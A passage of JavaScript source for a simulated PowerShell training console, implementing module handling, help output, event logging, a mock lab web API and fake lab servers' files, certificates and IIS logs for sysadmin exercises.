    var exports = Object.keys(made);
    if (this._moduleExports) exports = exports.filter(function (k) { return self._moduleExports.some(function (re) { return re.test(made[k].name); }); });
    if (manifest) { var fte = psd1Value(manifest, 'FunctionsToExport'); if (fte && fte !== '*' && !(isArr(fte) && fte.indexOf('*') >= 0)) { var allow = toArr(fte).map(function (x) { return wildToRe(x); }); exports = exports.filter(function (k) { return allow.some(function (re) { return re.test(made[k].name); }); }); } }
    this.functions = this.functions || {};
    var rootFns = this.functions; while (Object.getPrototypeOf(rootFns) && Object.getPrototypeOf(rootFns) !== Object.prototype) rootFns = Object.getPrototypeOf(rootFns);
    exports.forEach(function (k) { made[k].__module = name; made[k].__moduleFns = made; rootFns[k] = made[k]; if (self.functions !== rootFns) self.functions[k] = made[k]; });
    var mods = this.modules().filter(function (m) { return m[2].toLowerCase() !== name.toLowerCase(); });
    mods.push([manifest ? 'Script' : 'Script', manifest ? toStr(psd1Value(manifest, 'ModuleVersion') || '0.0') : '0.0', name, '{' + exports.map(function (k) { return made[k].name; }).join(', ') + '}', file.path]);
    this._modules = mods;
    if (b && b.sw('Verbose')) exports.forEach(function (k) { self.emitText('VERBOSE: Importing function \'' + made[k].name + '\'.', 'warn'); });
    return name;
  };
  var _importModule = COMMANDS['import-module'].impl;
  COMMANDS['import-module'].impl = function (b, input, ctx) {
    var spec = b.get('Name', 0);
    if (spec === undefined) throw new PSError('Import-Module needs a module name or the path to a .psm1 or .psd1 file.');
    var loaded = this.loadModule(spec, b);
    if (loaded) return [];
    return _importModule.call(this, b, input, ctx);
  };
  // A module's functions can call the module's private helpers.
  var _invokeFunction = Session.prototype.invokeFunction;
  Session.prototype.invokeFunction = function (fn, el, input) {
    if (!fn.__moduleFns) return _invokeFunction.call(this, fn, el, input);
    var keep = this.functions, merged = Object.create(keep || null), mf = fn.__moduleFns;
    Object.keys(mf).forEach(function (k) { merged[k] = mf[k]; });
    this.functions = merged;
    try { return _invokeFunction.call(this, fn, el, input); } finally { this.functions = keep; }
  };
  def('Export-ModuleMember', 'Chooses which functions in a .psm1 file the module shares.', function (b) {
    if (!this._inModule) throw new PSError('Export-ModuleMember : The Export-ModuleMember cmdlet can only be called from inside a module.');
    var f = b.get('Function', 0); this._moduleExports = (this._moduleExports || []).concat(toArr(f).map(function (x) { return wildToRe(x); }));
    return [];
  });
  def('Remove-Module', 'Unloads a module and its commands from this window.', function (b) {
    var name = toStr(b.get('Name', 0)), self = this, mods = this.modules(), hit = mods.filter(function (m) { return m[2].toLowerCase() === name.toLowerCase(); })[0];
    if (!hit) throw new PSError("Remove-Module : No modules were removed. Verify that the specification of modules to remove is correct and those modules exist in the runspace.");
    this._modules = mods.filter(function (m) { return m !== hit; });
    Object.keys(this.functions || {}).forEach(function (k) { if (self.functions[k].__module && self.functions[k].__module.toLowerCase() === name.toLowerCase()) delete self.functions[k]; });
    return [];
  });
  var _getModule = COMMANDS['get-module'].impl;
  COMMANDS['get-module'].impl = function (b, input, ctx) {
    var res = _getModule.call(this, b, input, ctx);
    if (b.sw('ListAvailable')) {
      var self = this, groups = [];
      this.modulePaths().slice(0, 2).forEach(function (mp) {
        var extra = [];
        Object.keys(self.fs).sort().forEach(function (k) {
          var nd = self.fs[k];
          if (nd.type !== 'file' || k.indexOf(mp.toLowerCase() + '\\') !== 0 || !/\.ps[dm]1$/.test(k) || (/\.psm1$/.test(k) && self.fs[k.replace(/\.psm1$/, '.psd1')])) return;
          var parts = nd.path.substr(mp.length + 1).split('\\'), name = parts[0], leaf = parts[parts.length - 1].replace(/\.ps[dm]1$/i, '');
          var ok = (parts.length === 2 || (parts.length === 3 && /^\d+(\.\d+)+$/.test(parts[1]))) && leaf.toLowerCase() === name.toLowerCase();
          if (!ok) return;
          var ver = /\.psd1$/i.test(k) ? toStr(psd1Value(nd.content, 'ModuleVersion') || '0.0') : (parts.length === 3 ? parts[1] : '0.0');
          if (!extra.some(function (e) { return e.Name === name && e.Version === ver; })) extra.push({ __type: 'PSModuleInfo', ModuleType: 'Script', Version: ver, Name: name, ExportedCommands: '' });
        });
        if (extra.length) groups = groups.concat([{ __formatted: true, lines: ['', '', '    Directory: ' + mp, ''] }]).concat(extra);
      });
      if (groups.length) res = groups.concat(res);
    }
    return res;
  };
  def('New-ModuleManifest', 'Writes a module manifest (.psd1): the module\'s version, author, description and what it exports.', function (b) {
    var p = toStr(b.get('Path', 0)), g = function (n, d) { return b.has(n) ? b.get(n) : d; };
    var list = function (v) { return v === undefined ? "@()" : "@(" + toArr(v).map(function (x) { return "'" + toStr(x) + "'"; }).join(', ') + ")"; };
    var guid = fakeHash(p + Date.now(), 32).toLowerCase(), gs = guid.substr(0, 8) + '-' + guid.substr(8, 4) + '-' + guid.substr(12, 4) + '-' + guid.substr(16, 4) + '-' + guid.substr(20, 12);
    var lines = ['#', '# Module manifest for module \'' + p.split('\\').pop().replace(/\.psd1$/i, '') + '\'', '#', '# Generated by: ' + toStr(g('Author', this.user)), '#', '# Generated on: ' + fmtDate(new Date(), 'M/d/yyyy'), '#', '', '@{', '',
      '# Script module or binary module file associated with this manifest.', "RootModule = '" + toStr(g('RootModule', '')) + "'", '', '# Version number of this module.', "ModuleVersion = '" + toStr(g('ModuleVersion', '1.0')) + "'", '',
      '# ID used to uniquely identify this module', "GUID = '" + gs + "'", '', '# Author of this module', "Author = '" + toStr(g('Author', this.user)) + "'", '',
      '# Description of the functionality provided by this module', "Description = '" + toStr(g('Description', '')) + "'", '',
      '# Minimum version of the Windows PowerShell engine required by this module', "PowerShellVersion = '" + toStr(g('PowerShellVersion', '5.1')) + "'", '',
      '# Functions to export from this module, for best performance, do not use wildcards and do not delete the entry, use an empty array if there are no functions to export.',
      'FunctionsToExport = ' + list(g('FunctionsToExport')), '', 'CmdletsToExport = @()', '', 'VariablesToExport = @()', '', 'AliasesToExport = @()', '', '}'];
    if (b.sw('WhatIf')) { this.emitText('What if: Performing the operation "Create" on target "' + this.resolvePath(p) + '".'); return []; }
    this.writeFile(p, lines.join('\r\n') + '\r\n', false);
    return b.sw('PassThru') ? lines : [];
  });
  def('Test-ModuleManifest', 'Checks a module manifest and shows what it says.', function (b) {
    var p = toStr(b.get('Path', 0)), nd = this.node(p);
    if (!nd) throw new PSError("Test-ModuleManifest : The specified module manifest '" + this.resolvePath(p) + "' could not be found.");
    var root = psd1Value(nd.content, 'RootModule'), dir = nd.path.substr(0, nd.path.lastIndexOf('\\'));
    if (root && !this.node(dir + '\\' + root)) throw new PSError("Test-ModuleManifest : The module manifest '" + nd.path + "' could not be processed because it is not a valid Windows PowerShell restricted language file. The root module '" + root + "' was not found.");
    return { __type: 'PSModuleInfo', ModuleType: 'Script', Version: toStr(psd1Value(nd.content, 'ModuleVersion') || '0.0'), Name: nd.path.split('\\').pop().replace(/\.psd1$/i, ''), ExportedCommands: '{' + toArr(psd1Value(nd.content, 'FunctionsToExport') || []).join(', ') + '}' };
  });
  var _getCommand = COMMANDS['get-command'].impl;
  COMMANDS['get-command'].impl = function (b, input, ctx) {
    if (b.has('Module')) {
      var mod = toStr(b.get('Module')).toLowerCase(), fns = this.functions || {};
      var list = Object.keys(fns).filter(function (k) { return fns[k].__module && fns[k].__module.toLowerCase() === mod; }).map(function (k) { var f = fns[k], m = /^([A-Za-z]+)-(.+)$/.exec(f.name) || [null, '', f.name]; return { __type: 'CommandInfo', CommandType: 'Function', Name: f.name, Version: '', Source: f.__module, Verb: m[1], Noun: m[2] }; });
      if (list.length) return list;
    }
    var res = _getCommand.call(this, b, input, ctx);
    var fns2 = this.functions || {};
    toArr(res).forEach(function (c) { if (c && c.CommandType === 'Function' && fns2[c.Name.toLowerCase()] && fns2[c.Name.toLowerCase()].__module) c.Source = fns2[c.Name.toLowerCase()].__module; });
    return res;
  };

  // ---- the lab web API (http://lab-web01/api) -------------------------------------------------
  Session.prototype.apiData = function () {
    if (!this._api) this._api = [
      { name: 'LAB-WEB01', role: 'Web', environment: 'Test', patchGroup: 'A', lastPatched: '2026-12-02', notes: '' },
      { name: 'LAB-WEB02', role: 'Web', environment: 'Test', patchGroup: 'B', lastPatched: '2026-11-18', notes: '' },
      { name: 'LAB-SQL01', role: 'Database', environment: 'Test', patchGroup: 'A', lastPatched: '2026-12-02', notes: '' }
    ];
    return this._api;
  };
  function apiError(code, text) { return new PSError('The remote server returned an error: (' + code + ') ' + text + '.'); }
  Session.prototype.apiCall = function (b, cmdName) {
    var uri = toStr(b.get('Uri', 0)), method = toStr(b.get('Method') || 'GET').toUpperCase();
    var m = /^https?:\/\/(lab-web01|lab-web01\.lab\.local|localhost)(:\d+)?(\/[^?#]*)?(\?[^#]*)?$/i.exec(uri);
    if (!m) throw new PSError(cmdName + ' : Unable to connect to the remote server. (Practice console: only the lab API at http://lab-web01/api answers.)');
    var path = (m[3] || '/').replace(/\/+$/, '').toLowerCase(), query = m[4] || '';
    var headers = b.get('Headers'), key = null;
    if (headers && headers.__hash) Object.keys(headers.__data).forEach(function (k) { if (k === 'x-api-key') key = headers.__data[k]; });
    if (key && key.__type === 'SecureString') throw new PSError(cmdName + ' : The remote server returned an error: (401) Unauthorized. (The header held a SecureString object, not the key text. Use Get-Secret -AsPlainText to read the key just before the call.)');
    if (path === '/api/health' || path === '/api') return { status: 200, body: { status: 'ok', version: '1.4', server: 'LAB-WEB01' } };
    if (!/^\/api\/servers/.test(path)) throw new PSError(cmdName + ' : ' + apiError(404, 'Not Found').message);
    if (toStr(key) !== 'lab-api-key-not-real') throw new PSError(cmdName + ' : ' + apiError(401, 'Unauthorized').message + (key ? '' : ' (This API wants its key in an X-Api-Key header.)'));
    var data = this.apiData(), one = /^\/api\/servers\/([\w-]+)$/.exec(path);
    if (!one) {
      if (method === 'POST') {
        var nb = this.apiBody(b, cmdName); if (!nb.name) throw new PSError(cmdName + ' : ' + apiError(400, 'Bad Request').message + ' (A new server needs a name.)');
        if (data.some(function (s) { return s.name.toLowerCase() === toStr(nb.name).toLowerCase(); })) throw new PSError(cmdName + ' : ' + apiError(409, 'Conflict').message);
        var rec = { name: toStr(nb.name).toUpperCase(), role: toStr(nb.role || ''), environment: toStr(nb.environment || 'Test'), patchGroup: toStr(nb.patchGroup || ''), lastPatched: '', notes: toStr(nb.notes || '') };
        data.push(rec); return { status: 201, body: rec };
      }
      if (method !== 'GET') throw new PSError(cmdName + ' : ' + apiError(405, 'Method Not Allowed').message);
      var list = data.slice(), qm = /[?&]role=([^&]+)/i.exec(query);
      if (qm) list = list.filter(function (s) { return s.role.toLowerCase() === decodeURIComponent(qm[1]).toLowerCase(); });
      return { status: 200, body: list };
    }
    var srv = data.filter(function (s) { return s.name.toLowerCase() === one[1].toLowerCase(); })[0];
    if (!srv) throw new PSError(cmdName + ' : ' + apiError(404, 'Not Found').message);
    if (method === 'GET') return { status: 200, body: srv };
    if (method === 'PUT' || method === 'PATCH') {
      var body = this.apiBody(b, cmdName);
      Object.keys(body).forEach(function (k) { if (k === 'name') return; if (!(k in srv)) throw new PSError(cmdName + ' : ' + apiError(400, 'Bad Request').message + " (The API has no field called '" + k + "'.)"); srv[k] = toStr(body[k]); });
      return { status: 200, body: srv };
    }
    if (method === 'DELETE') throw new PSError(cmdName + ' : ' + apiError(403, 'Forbidden').message + ' (The lab API does not let anyone delete servers.)');
    throw new PSError(cmdName + ' : ' + apiError(405, 'Method Not Allowed').message);
  };
  Session.prototype.apiBody = function (b, cmdName) {
    var raw = b.get('Body');
    if (raw === undefined) throw new PSError(cmdName + ' : ' + apiError(400, 'Bad Request').message + ' (Send the change as JSON with -Body.)');
    if (raw && raw.__hash) { var o = {}; Object.keys(raw.__data).forEach(function (k) { o[raw.__keys[k]] = raw.__data[k]; }); return o; }
    try { return JSON.parse(toStr(raw)); } catch (ex) { throw new PSError(cmdName + ' : ' + apiError(400, 'Bad Request').message + ' (The body is not valid JSON. Build it with ConvertTo-Json.)'); }
  };
  def('Invoke-RestMethod', 'Calls a web API and turns the JSON it sends back into objects. (Simulated: the lab API at http://lab-web01/api answers.)', function (b) {
    var r = this.apiCall(b, 'Invoke-RestMethod'), v = fromJsonVal(JSON.parse(JSON.stringify(r.body)));
    return isArr(v) ? [v] : v;
  });
  def('Invoke-WebRequest', 'Calls a web page or API and gives you the raw response: status code, headers and content. (Simulated: the lab API at http://lab-web01/api answers.)', function (b) {
    var r = this.apiCall(b, 'Invoke-WebRequest'), text = JSON.stringify(r.body);
    var h = newHash(); [['Content-Type', 'application/json; charset=utf-8'], ['Server', 'Microsoft-IIS/10.0'], ['Content-Length', String(text.length)]].forEach(function (x) { h.__data[x[0].toLowerCase()] = x[1]; h.__keys[x[0].toLowerCase()] = x[0]; });
    return { __type: 'WebResponse', StatusCode: r.status, StatusDescription: r.status === 201 ? 'Created' : 'OK', Content: text, RawContent: 'HTTP/1.1 ' + r.status + ' OK\r\nContent-Type: application/json\r\n\r\n' + text, Headers: h, RawContentLength: text.length };
  });
  LIST_TYPES.WebResponse = ['StatusCode', 'StatusDescription', 'Content', 'RawContent', 'Headers', 'RawContentLength'];

  // ---- comment-based help for your own functions ---------------------------------------
  function helpSections(text) {
    var secs = {}, order = [], cur = null;
    text.split('\n').forEach(function (line) {
      var k = /^\s*\.([A-Za-z]+)\s*(.*)$/.exec(line);
      if (k) { cur = k[1].toUpperCase() + (k[2] ? ' ' + k[2].trim() : ''); if (!secs[cur]) { secs[cur] = []; order.push(cur); } else if (/^EXAMPLE/.test(cur)) { cur = cur + ' ' + order.length; secs[cur] = []; order.push(cur); } return; }
      if (cur) secs[cur].push(line);
    });
    Object.keys(secs).forEach(function (k) {
      var ls = secs[k], ind = Infinity;
      ls.forEach(function (l) { if (l.trim()) ind = Math.min(ind, /^\s*/.exec(l)[0].length); });
      secs[k] = ls.map(function (l) { return l.substr(ind === Infinity ? 0 : ind); }).join('\n').replace(/^\s*\n|\s+$/g, '');
    });
    return { secs: secs, order: order };
  }
  var _functionHelp = Session.prototype.functionHelp;
  Session.prototype.functionHelp = function (fn, b) {
    var base = _functionHelp.call(this, fn);
    if (!fn.help) return base;
    var hs = helpSections(fn.help), s = hs.secs, ind = function (t, n) { var p = new Array((n || 4) + 1).join(' '); return t.split('\n').map(function (l) { return l ? p + l : ''; }).join('\n'); };
    var syntax = (/SYNTAX\n([\s\S]*?)\nALIASES/.exec(base) || [null, '    ' + fn.name])[1].replace(/\s+$/, '');
    var examples = hs.order.filter(function (k) { return /^EXAMPLE/.test(k); });
    var sw = function (n) { return b && b.sw && b.sw(n); };
    var out = ['', 'NAME', '    ' + fn.name, ''];
    if (s.SYNOPSIS) out.push('SYNOPSIS', ind(s.SYNOPSIS), '');
    if (sw('Examples')) {
      examples.forEach(function (k, i) { out.push('    -------------------------- EXAMPLE ' + (i + 1) + ' --------------------------', '', ind(s[k]), ''); });
      return out.join('\n');
    }
    if (b && b.has && b.has('Parameter')) {
      var pn = toStr(b.get('Parameter')).toLowerCase(), pk = hs.order.filter(function (k) { return k.toLowerCase() === 'parameter ' + pn; })[0];
      var pdef = fn.params.filter(function (p) { return p.name.toLowerCase() === pn; })[0];
      if (!pdef) throw new PSError('Get-Help : No parameter matches criteria ' + b.get('Parameter') + '.');
      return ['', '-' + pdef.name + (pdef.type && !/^switch$/i.test(pdef.type) ? ' <' + pdef.type + '>' : ''), pk ? ind(s[pk]) : '', '', '    Required?                    ' + (this.paramFlag(pdef, 'mandatory', null) ? 'true' : 'false'), ''].join('\n');
    }
    out.push('', 'SYNTAX', syntax, '');
    if (s.DESCRIPTION) out.push('', 'DESCRIPTION', ind(s.DESCRIPTION), '');
    if (sw('Full') || sw('Detailed')) {
      out.push('', 'PARAMETERS');
      var self = this;
      fn.params.forEach(function (p) {
        var pk2 = hs.order.filter(function (k) { return k.toLowerCase() === 'parameter ' + p.name.toLowerCase(); })[0];
        out.push('    -' + p.name + (p.type && !/^switch$/i.test(p.type) ? ' <' + p.type + '>' : ''), pk2 ? ind(s[pk2], 8) : '        (no .PARAMETER help for this one)');
        if (sw('Full')) out.push('', '        Required?                    ' + (self.paramFlag(p, 'mandatory', null) ? 'true' : 'false'), '        Default value                ' + (p.def ? '(set)' : ''));
        out.push('');
      });
      examples.forEach(function (k, i) { out.push('    -------------------------- EXAMPLE ' + (i + 1) + ' --------------------------', '', ind(s[k]), ''); });
      if (s.NOTES) out.push('NOTES', ind(s.NOTES), '');
    } else {
      out.push('', 'REMARKS', '    To see the examples, type: "get-help ' + fn.name + ' -examples".', '    For more information, type: "get-help ' + fn.name + ' -detailed".', '    For technical information, type: "get-help ' + fn.name + ' -full".');
    }
    return out.join('\n');
  };



  // ---- writing to the Application event log, so monitoring can see a failed run ----
  def('New-EventLog', 'Registers an event source, so a script can write to an event log under its own name (needs an elevated window).', function (b) {
    var src = toStr(b.get('Source')), log = toStr(b.get('LogName') || 'Application');
    this._evSources = this._evSources || {};
    if (this._evSources[src.toLowerCase()]) throw new PSError('New-EventLog : The "' + src + '" source is already registered on the "localhost" computer.');
    this._evSources[src.toLowerCase()] = log; return [];
  });
  def('Write-EventLog', 'Writes an entry to an event log, where monitoring tools can pick it up.', function (b) {
    var src = toStr(b.get('Source')), log = toStr(b.get('LogName')).toLowerCase();
    if (!(this._evSources || {})[src.toLowerCase()]) throw new PSError('Write-EventLog : The source name "' + src + '" does not exist on computer "localhost". Register it once with New-EventLog -LogName Application -Source ' + src + ' (in an elevated window).');
    this._evWritten = this._evWritten || [];
    this._evWritten.unshift({ log: log, source: src, id: Number(b.get('EventId') || 0), level: toStr(b.get('EntryType') || 'Information'), msg: toStr(b.get('Message')), time: new Date() });
    return [];
  });
  var _sampleEvents = sampleEvents;
  sampleEvents = function (log) {
    var mine = (this && this._evWritten) || (sampleEvents._session && sampleEvents._session._evWritten) || [];
    var base = _sampleEvents(log), top = base.length ? base[0].index : 1000;
    return mine.filter(function (e) { return e.log === log; }).map(function (e, i) { return { index: top + mine.length - i, time: e.time, level: e.level, source: e.source, id: e.id, msg: e.msg }; }).concat(base);
  };
  ['get-eventlog', 'get-winevent'].forEach(function (cn) { var orig = COMMANDS[cn].impl; COMMANDS[cn].impl = function (b, input, ctx) { sampleEvents._session = this; try { return orig.call(this, b, input, ctx); } finally { sampleEvents._session = null; } }; });


  // Each lab server has its own certificates: LAB-WEB01 (this computer) has the three in makeCerts,
  // LAB-WEB02 and LAB-SQL01 have one each, so remote checks give different answers per server.
  function remoteCerts(name) {
    var now = new Date();
    function add(d) { var x = new Date(now.getTime()); x.setDate(x.getDate() + d); return x; }
    if (name === 'LAB-WEB02') return [{ __type: 'Cert', Thumbprint: '2B3C4D5E6F708192A3B4C5D6E7F8091A2B3C4D5E', Subject: 'CN=lab-web02.lab.local', Issuer: 'CN=Lab Issuing CA', NotBefore: add(-315), NotAfter: add(50), HasPrivateKey: true, FriendlyName: 'Lab web certificate', SerialNumber: '6100000013ABCDEF', DnsNameList: ['lab-web02.lab.local', 'lab-web02'], EnhancedKeyUsageList: ['Server Authentication (1.3.6.1.5.5.7.3.1)'] }];
    if (name === 'LAB-SQL01') return [{ __type: 'Cert', Thumbprint: '3C4D5E6F708192A3B4C5D6E7F8091A2B3C4D5E6F', Subject: 'CN=lab-sql01.lab.local', Issuer: 'CN=Lab Issuing CA', NotBefore: add(-215), NotAfter: add(150), HasPrivateKey: true, FriendlyName: 'SQL Server certificate', SerialNumber: '6100000021ABCDEF', DnsNameList: ['lab-sql01.lab.local', 'lab-sql01'], EnhancedKeyUsageList: ['Server Authentication (1.3.6.1.5.5.7.3.1)'] }];
    return null;
  }
  Object.defineProperty(Session.prototype, 'certs', {
    configurable: true,
    get: function () {
      var c = this.vars ? toStr(this.vars['env:computername'] || '').toUpperCase() : '';
      if (c && c !== COMPUTER) { this._remoteCerts = this._remoteCerts || {}; if (!this._remoteCerts[c]) this._remoteCerts[c] = remoteCerts(c); if (this._remoteCerts[c]) return this._remoteCerts[c]; }
      return this._certs;
    },
    set: function (v) { this._certs = v; }
  });


  // =====================================================================================
  // ---- Sysadmin course: each lab server has its own files, services, features, events,
  // ---- registry, IIS and disks; plus SQL Server, Redmine and site checks ----------------
  // =====================================================================================
  ['new-pssession', 'remove-pssession', 'get-pssession', 'restart-computer', 'install-windowsfeature', 'get-iissite', 'get-iisapppool', 'get-website', 'get-webbinding', 'invoke-sqlcmd'].forEach(function (n) { var i = UNSUPPORTED.indexOf(n); if (i >= 0) UNSUPPORTED.splice(i, 1); });
  // A full path to a known program (C:\Windows\System32\inetsrv\appcmd.exe) runs that program.
  var _runCommandSA = Session.prototype.runCommand;
  Session.prototype.runCommand = function (el, input, isFirst) {
    if (el && typeof el.name === 'string' && /[\\\/]/.test(el.name) && !/\.ps1$/i.test(el.name)) {
      var leaf = el.name.replace(/^.*[\\\/]/, '').replace(/\.exe$/i, '').toLowerCase();
      if (COMMANDS[leaf] && COMMANDS[leaf].app) { var c = {}; for (var k in el) c[k] = el[k]; c.name = leaf; el = c; }
    }
    return _runCommandSA.call(this, el, input, isFirst);
  };
  function curHost(s) { var c = s && s.vars ? toStr(s.vars['env:computername'] || '').toUpperCase() : ''; c = c.split('.')[0]; return (c && c !== 'LOCALHOST' && c !== '.') ? c : COMPUTER; }
  function withHost(session, name, fn) {
    var saved = session.vars, remote = Object.create(saved), nm = toStr(name).split('.')[0].toUpperCase();
    if (nm === 'LOCALHOST' || nm === '.') nm = COMPUTER;
    remote['env:computername'] = nm; session.vars = remote;
    try { return fn(); } finally { session.vars = saved; }
  }
  function labHost(name) { var n = toStr(name).toLowerCase().split('.')[0]; return LAB_SERVERS.indexOf(n) >= 0; }
  function eachHost(session, b, cmdName, fn) {
    // Runs fn once per -ComputerName (or once here), with that server as "this computer".
    if (!b.has('ComputerName')) return fn(curHost(session));
    var out = [];
    toArr(b.get('ComputerName')).forEach(function (n) {
      if (!labHost(n)) { session.nonTerm(cmdName + ' : The RPC server is unavailable. (' + toStr(n) + ': the computer name could not be resolved.)', ctxFor(b)); return; }
      out = out.concat(toArr(withHost(session, n, function () { return fn(curHost(session)); })));
    });
    return out;
  }

  // ---- per-server files: on another server, C:\x is \\SERVER\C$\x ----
  var _resolvePathSA = Session.prototype.resolvePath;
  Session.prototype.resolvePath = function (p) {
    var raw = toStr(p);
    if (/^iis:/i.test(raw)) return raw.replace(/\//g, '\\');
    var r = _resolvePathSA.call(this, p);
    var m = /^\\\\([\w.-]+)\\([A-Za-z])\$(\\.*)?$/.exec(r);
    if (m) {
      var h = m[1].split('.')[0].toUpperCase(), rest = (m[3] || '').replace(/\\+$/, '');
      if (h === COMPUTER || h === 'LOCALHOST') return m[2].toUpperCase() + ':\\' + rest.replace(/^\\/, '');
      return '\\\\' + h + '\\' + m[2].toUpperCase() + '$' + rest;
    }
    var host = curHost(this);
    if (host !== COMPUTER && /^[A-Za-z]:\\/.test(r)) {
      var u = '\\\\' + host + '\\' + r.charAt(0).toUpperCase() + '$' + (r.length > 3 ? '\\' + r.substr(3) : '');
      if (this.fs[u.toLowerCase()] || !this.fs[r.toLowerCase()] || (/^[a-z]:\\program files( \(x86\))?\\/i.test(r) && this.fs[u.toLowerCase().replace(/\\[^\\]+$/, '')])) return u;
    }
    return r;
  };
  var _parentOfSA = Session.prototype.parentOf;
  Session.prototype.parentOf = function (p) {
    var m = /^(\\\\[^\\]+\\[^\\]+)(\\.*)?$/.exec(p);
    if (m) { if (!m[2]) return '\\\\' + p.split('\\')[2]; var i = p.lastIndexOf('\\'); return p.substr(0, i); }
    return _parentOfSA.call(this, p);
  };

  function ymd(d) { return String(d.getFullYear()).substr(2) + ('0' + (d.getMonth() + 1)).slice(-2) + ('0' + d.getDate()).slice(-2); }
  function isoDay(d) { return d.getFullYear() + '-' + ('0' + (d.getMonth() + 1)).slice(-2) + '-' + ('0' + d.getDate()).slice(-2); }
  var IIS_FIELDS = '#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) cs(Referer) sc-status sc-substatus sc-win32-status time-taken';
  function iisLog(day, ip, lines) {
    var head = ['#Software: Microsoft Internet Information Services 10.0', '#Version: 1.0', '#Date: ' + isoDay(day) + ' 00:00:01', IIS_FIELDS];
    return head.concat(lines.map(function (l) { return isoDay(day) + ' ' + l[0] + ' ' + ip + ' ' + l[1] + ' ' + l[2] + ' - ' + l[3] + ' - ' + l[4] + ' Mozilla/5.0+(Windows+NT+10.0) - ' + l[5] + ' ' + l[6] + ' ' + l[7] + ' ' + l[8]; })).join('\r\n') + '\r\n';
  }
  var APPSETTINGS = function (db, thumb) {
    return '{\r\n  "Database": {\r\n    "Server": "LAB-SQL01",\r\n    "Name": "' + db + '"\r\n  },\r\n  "Certificate": {\r\n    "Thumbprint": "' + thumb + '"\r\n  },\r\n  "Logging": {\r\n    "Level": "Information"\r\n  }\r\n}\r\n';
  };
  var WEBCONFIG = '<?xml version="1.0" encoding="utf-8"?>\r\n<configuration>\r\n  <system.webServer>\r\n    <defaultDocument>\r\n      <files>\r\n        <add value="index.html" />\r\n      </files>\r\n    </defaultDocument>\r\n  </system.webServer>\r\n</configuration>\r\n';
  var REPORTS_BAD = '<?xml version="1.0" encoding="utf-8"?>\r\n<configuration>\r\n  <system.webServer>\r\n    <httpErrors errorMode="Detailed" />\r\n    <staticContent>\r\n      <clientCache cacheControlMode="UseMaxAge" cacheControlMaxAge="1.00:00:00" />\r\n    </staticContent>\r\n  </system.webServer>\r\n<configuration>\r\n';
  var REPORTS_GOOD = REPORTS_BAD.replace(/<configuration>\r\n$/, '</configuration>\r\n');
  var _makeFsSA = makeFs;
  makeFs = function () {
    var fs = _makeFsSA();
    function dir(p, age) { fs[p.toLowerCase()] = { type: 'dir', path: p, mtime: daysAgo(age || 10, 9), ctime: daysAgo(200, 9) }; }
    function file(p, content, age, size) { var d = daysAgo(age === undefined ? 1 : age, 14); fs[p.toLowerCase()] = { type: 'file', path: p, content: content || '', mtime: d, ctime: d, size: size }; }
    var today = new Date();
    // LAB-WEB01 (this computer)
    ['C:\\ProgramData', 'C:\\ProgramData\\LabAgent', 'C:\\inetpub', 'C:\\inetpub\\wwwroot', 'C:\\inetpub\\LabApp', 'C:\\inetpub\\LabApp\\reports', 'C:\\inetpub\\logs', 'C:\\inetpub\\logs\\LogFiles',
      'C:\\inetpub\\logs\\LogFiles\\W3SVC1', 'C:\\inetpub\\logs\\LogFiles\\W3SVC2', 'C:\\Lab\\Deploy', 'C:\\Lab\\Deploy\\LabApp-2.4', 'C:\\Lab\\Deploy\\LabApp-2.4\\bin', 'C:\\Lab\\Deploy\\LabApp-2.4\\wwwroot',
      'C:\\Lab\\Alerts', 'C:\\Lab\\Certs', 'C:\\Lab\\Baseline'].forEach(function (d) { if (!fs[d.toLowerCase()]) dir(d, 30); });
    file('C:\\ProgramData\\LabAgent\\agent.config.bak', '<agent>\r\n  <server>LAB-WEB01</server>\r\n  <collector>http://lab-mon01:17778</collector>\r\n  <intervalSeconds>60</intervalSeconds>\r\n</agent>\r\n', 40);
    file('C:\\ProgramData\\LabAgent\\README.txt', 'Lab Monitoring Agent\r\nReads agent.config in this folder when the service starts.\r\nA copy of the last good config is kept as agent.config.bak.\r\n', 120);
    file('C:\\inetpub\\wwwroot\\iisstart.htm', '<!DOCTYPE html><html><head><title>IIS Windows Server</title></head><body><img src="iisstart.png" alt="IIS"></body></html>\r\n', 300);
    file('C:\\inetpub\\LabApp\\index.html', '<!DOCTYPE html><html><head><title>LabApp</title></head><body><h1>LabApp</h1></body></html>\r\n', 20);
    file('C:\\inetpub\\LabApp\\web.config', WEBCONFIG, 20);
    file('C:\\inetpub\\LabApp\\appsettings.json', APPSETTINGS('LabApp', '1A2B3C4D5E6F708192A3B4C5D6E7F8091A2B3C4D'), 20);
    file('C:\\inetpub\\LabApp\\reports\\index.html', '<!DOCTYPE html><html><head><title>Reports</title></head><body><h1>Reports</h1></body></html>\r\n', 20);
    file('C:\\inetpub\\LabApp\\reports\\web.config', REPORTS_BAD, 0);
    var ok = function (t, uri, ip) { return [t, 'GET', uri, 8080, ip, 200, 0, 0, 15]; };
    file('C:\\inetpub\\logs\\LogFiles\\W3SVC2\\u_ex' + ymd(daysAgo(1)) + '.log', iisLog(daysAgo(1), '10.10.20.21', [ok('09:12:03', '/', '10.10.30.15'), ok('09:12:04', '/reports/', '10.10.30.15'), ok('13:40:51', '/reports/', '10.10.30.44'), ok('16:02:18', '/', '10.10.30.44')]), 1, 2048);
    file('C:\\inetpub\\logs\\LogFiles\\W3SVC2\\u_ex' + ymd(today) + '.log', iisLog(today, '10.10.20.21', [ok('08:01:10', '/', '10.10.30.15'), ['08:14:22', 'GET', '/reports/', 8080, '10.10.30.15', 500, 19, 13, 31],
      ok('08:14:40', '/', '10.10.30.15'), ['08:20:05', 'GET', '/reports/', 8080, '10.10.30.44', 500, 19, 13, 28], ['08:31:57', 'GET', '/reports/summary.html', 8080, '10.10.30.44', 500, 19, 13, 30],
      ['08:45:12', 'GET', '/missing.png', 8080, '10.10.30.15', 404, 0, 2, 3], ok('08:52:09', '/', '10.10.30.71'), ['09:03:44', 'GET', '/reports/', 8080, '10.10.30.71', 500, 19, 13, 29]]), 0, 2400);
    file('C:\\inetpub\\logs\\LogFiles\\W3SVC1\\u_ex' + ymd(today) + '.log', iisLog(today, '10.10.20.21', [['08:00:00', 'GET', '/', 80, '10.10.30.15', 200, 0, 0, 2]]), 0, 600);
    var deploy = [['bin\\LabApp.dll', 'MZ LabApp 2.4.0 build 3112', 2204160], ['bin\\LabApp.Data.dll', 'MZ LabApp.Data 2.4.0', 913408], ['bin\\Newtonsoft.Json.dll', 'MZ Json 13.0.3', 711952],
